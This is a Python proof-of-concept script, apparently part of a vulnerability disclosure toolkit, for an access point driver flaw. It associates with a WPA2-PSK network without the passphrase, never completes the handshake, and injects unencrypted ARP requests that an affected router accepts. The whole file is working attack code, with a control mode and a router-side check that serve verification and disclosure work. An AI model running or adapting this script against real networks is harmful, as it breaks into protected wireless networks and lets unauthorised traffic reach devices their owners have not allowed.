#!/usr/bin/env python3
"""Unencrypted data frames are accepted from an associated station before the 4-way handshake has completed.

On a WPA2-PSK network a station can associate without knowing the passphrase (the passphrase is only proven in the
4-way handshake). This proof associates, never answers the handshake, and sends three UNENCRYPTED ARP requests.
On an affected driver they are accepted and delivered to the router's own network stack: the access point's ARP table
learns SENDER_IP at --sta. The result is read on the router, not from the air.
With --control the association is done but no data frame is sent.
The station record lives only until the handshake times out (a few seconds), then the sequence can be repeated.
"""
import time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def main():
    p = A.base_parser(__doc__)
    p.add_argument('sender_ip'); p.add_argument('target_ip'); p.add_argument('--control', action='store_true')
    a = p.parse_args()
    air = A.Air(a); ssid = a.ssid.encode(); sta = d.mac(a.sta); air.listen()
    sip, tip = [bytes(int(x) for x in s.split('.')) for s in (a.sender_ip, a.target_ip)]
    A.say('authentication status', A.open_auth(air, sta))
    r = A.associate(air, sta, ssid, d.rsn(d.AKM_PSK, 0) + d.TAIL)
    A.say('WPA2-PSK association:', 'no response seen' if r is None else 'status %d AID %d' % r)
    if not a.control:
        for k in range(3):
            air.send(d.arp_request(air.bssid, sta, sip, tip, seq=0x20 + k), 'plaintext ARP request'); time.sleep(0.05)
        A.say('3 unencrypted ARP requests sent (who-has %s tell %s)' % (a.target_ip, a.sender_ip))
    time.sleep(0.4)
    A.say('now check on the access point:  grep -i %s /proc/net/arp' % d.macs(sta))
    time.sleep(2); air.send(d.deauth(air.bssid, sta), 'deauthentication (clean-up)'); air.close()


if __name__ == '__main__':
    main()
